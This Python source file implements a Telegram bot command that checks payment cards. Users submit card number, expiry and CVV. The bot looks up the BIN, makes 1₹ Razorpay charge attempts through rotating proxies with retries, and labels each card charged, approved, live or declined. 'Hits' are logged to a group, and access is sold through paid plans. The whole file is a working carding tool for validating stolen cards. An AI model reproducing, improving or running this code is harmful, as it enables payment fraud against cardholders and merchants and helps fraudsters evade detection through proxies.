import random, time, html, uuid, requests as req
from telethon import events
import config, utils, database as db
from utils import sbold, premium_emoji, format_hit_log, send_hit_log, CC_PATTERN
from Commands.Admin.plan import get_user_plan, PLANS
from .jobs import start_job, finish_job, has_active_job, BUSY_SINGLE_MESSAGE

def find_card(text):
    m = CC_PATTERN.search(text)
    if m:
        return m.group(1), m.group(2), m.group(3), m.group(4)
    return None

def get_bin_info(bin_num):
    for attempt in range(config.BIN_RETRY):
        try:
            r = req.get(f"https://bins.antipublic.cc/bins/{bin_num}", timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
            if r.status_code == 200:
                data = r.json()
                brand = data.get('brand') or ''
                bank = data.get('bank') if isinstance(data.get('bank'), str) else (data.get('bank', {}) or {}).get('name', '')
                if brand or bank:
                    return {
                        'brand': brand or 'N/A', 'type': data.get('type') or 'N/A',
                        'bank': bank or 'N/A',
                        'country_name': data.get('country_name') or (data.get('country', {}) or {}).get('name', 'N/A'),
                        'country_flag': data.get('country_flag') or '',
                        'level': data.get('level') or '', 'bin': data.get('bin') or bin_num,
                    }
        except:
            pass
        time.sleep(0.3)
    return {}

from Api.razorpay import check_card

def register(client):
    @client.on(events.NewMessage(pattern=r'^/rz(\s|$|@)'))
    async def rz_command(event):
        uid = event.sender_id
        if not utils.is_authorized(event):
            return
        if not await utils.require_membership(client, event):
            return
        if utils.is_banned(uid):
            await event.reply("𝗬𝗼𝘂 𝗮𝗿𝗲 𝗕𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!")
            return
        utils.add_user(uid)

        if has_active_job(uid):
            await event.reply(BUSY_SINGLE_MESSAGE)
            return

        card = None
        text = event.text
        if len(text.split()) > 1:
            card = find_card(text)
        if not card and event.is_reply:
            replied = await event.get_reply_message()
            if replied and replied.text:
                card = find_card(replied.text)
        if not card:
            await event.reply((
                "𝗨𝘀𝗮𝗴𝗲\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "┗ `/rz cc|mm|yy|cvv`\n\n"
                "𝗢𝗿 𝗿𝗲𝗽𝗹𝘆 𝘁𝗼 𝗮 𝗺𝗲𝘀𝘀𝗮𝗴𝗲 𝘄𝗶𝘁𝗵 𝗰𝗮𝗿𝗱."
            ))
            return

        job_id = str(uuid.uuid4())
        if not start_job(uid, "rz", job_id):
            await event.reply(BUSY_SINGLE_MESSAGE)
            return

        try:
            cc, mes, ano, cvv = card
            plan_type, plan_name, _, _ = get_user_plan(uid)
            plan_display = sbold(plan_type.upper()) if plan_type else sbold('FREE')
            fname = (event.sender.first_name or "").replace('[', '').replace(']', '')

            wait = await event.reply(utils.premium_emoji(
                f"{sbold('Processing ⭕️')}\n"
                f"━━━━━━━━━━━━━━━━━\n"
                f"┗ {sbold('Checking card on Razorpay...')}"
            ), parse_mode='html')

            bin_info = get_bin_info(cc[:6])
            brand = bin_info.get('brand', 'N/A')
            card_type = bin_info.get('type', 'N/A')
            bank = bin_info.get('bank', 'N/A')
            country = bin_info.get('country_name', 'N/A')
            flag = bin_info.get('country_flag', '')

            full_card = f"{cc}|{mes}|{ano}|{cvv}"
            t0 = time.time()

            _, proxy_raw = utils.get_proxy_dict()
            from_queue = bool(proxy_raw)
            if not proxy_raw:
                proxy_raw = utils.get_global_proxy()
            if not proxy_raw:
                try:
                    await client.delete_messages(event.chat_id, [wait.id])
                except:
                    pass
                await event.reply("╰ 𝗡𝗼 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝗮𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲")
                return

            data = {}
            for attempt in range(config.RETRY_ON_ERRORS + 1):
                data = check_card(full_card, proxy_raw)
                rl = data.get("Response", "").lower()
                if not any(kw in rl for kw in config.ERROR_KEYWORDS):
                    break
            if from_queue:
                utils.release_proxy(proxy_raw)

            t = time.time() - t0
            clean_resp = data.get("Response", "UNKNOWN")
            resp_lower = clean_resp.lower()
            gateway = data.get("Gate", "Razorpay 1₹")
            price = data.get("Price", "1₹")
            charged_flag = data.get("Charged", "False")
            approved_flag = data.get("Approved", "False")
            rzp_resp = data.get("RazorpayResponse", "")
            final_resp = data.get("FinalResponse", "")

            is_charged = charged_flag == "True" or "transaction success" in resp_lower or "pay" in resp_lower
            is_approved = approved_flag == "True" or "insufficient" in resp_lower or "maximum transaction limit" in resp_lower
            is_live = "incorrect_cvv" in resp_lower or "ccn" in resp_lower or "cvv" in resp_lower

            if is_charged:
                title = sbold("CHARGED") + " 💎"
                tag, label = "💎", "CHARGED"
                db.incr_user_stat(uid, "charged")
            elif is_approved:
                title = sbold("APPROVED") + " ✅"
                tag, label = "✅", "APPROVED"
                db.incr_user_stat(uid, "approved")
            elif is_live:
                title = sbold("LIVE") + " ⚡️"
                tag, label = "⚡️", "LIVE"
                db.incr_user_stat(uid, "approved")
            else:
                title = sbold("DECLINED") + " ❌"
                tag, label = "❌", "DECLINED"

            try:
                await client.delete_messages(event.chat_id, [wait.id])
            except:
                pass

            gw_display = gateway if gateway and gateway != "UNKNOWN" else "Razorpay 1₹"

            brand_u = brand.upper() if brand not in ("N/A", "/") else brand
            btype_u = card_type.upper() if card_type not in ("N/A", "/") else card_type
            lvl = bin_info.get('level', '')
            lvl_str = f" | {lvl.upper()}" if lvl and lvl not in ("N/A", "UNKNOWN", "", "/") else ""
            bin_line = f"{brand_u} | {btype_u}{lvl_str}"

            result = (
                f"{title}\n"
                f"━━━━━━━━━━━━━━━━━\n"
                f"{sbold('Card')}: <code>{full_card}</code>\n"
                f"{sbold('Response')}: {sbold(html.escape(clean_resp))}\n"
                f"{sbold('Gateway')}: {sbold(html.escape(gw_display))}\n"
            )
            if rzp_resp:
                result += f"{sbold('Razorpay Resp')}: <code>{html.escape(rzp_resp[:200])}</code>\n"
            if final_resp:
                result += f"{sbold('Final Resp')}: <code>{html.escape(final_resp[:200])}</code>\n"
            result += (
                f"━━━━━━━━━━━━━━━━━\n"
                f"{sbold('BIN')}: {sbold(html.escape(bin_line))}\n"
                f"{sbold('Bank')}: {sbold(html.escape(bank))}\n"
                f"{sbold('Country')}: {sbold(html.escape(country))} {flag}\n"
                f"━━━━━━━━━━━━━━━━━\n"
                f"{sbold('User')}: <a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
            )

            if is_charged or is_approved or is_live:
                user_tag = f"<a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
                log_text = format_hit_log(gw_display, clean_resp, price, user_tag, tag, label)
                await send_hit_log(client, log_text)
                try:
                    if not is_charged: raise Exception
                    if False: await client.send_message(config.LOGS_GROUP,
                        f"{sbold(label)} {tag}\n"
                        f"━━━━━━━━━━━━━━━━━\n"
                        f"{sbold('Card')}: <code>{full_card}</code>\n"
                        f"{sbold('Response')}: {sbold(html.escape(clean_resp))}\n"
                        f"{sbold('Gateway')}: {sbold(html.escape(gw_display))}",
                        parse_mode='html')
                except:
                    pass

            if is_charged:
                try:
                    sent = await client.send_message(uid, premium_emoji(result), parse_mode='html')
                    await client.pin_message(uid, sent.id)
                except:
                    pass

            await event.reply(premium_emoji(result), parse_mode='html')
        finally:
            finish_job(uid, "rz", job_id)
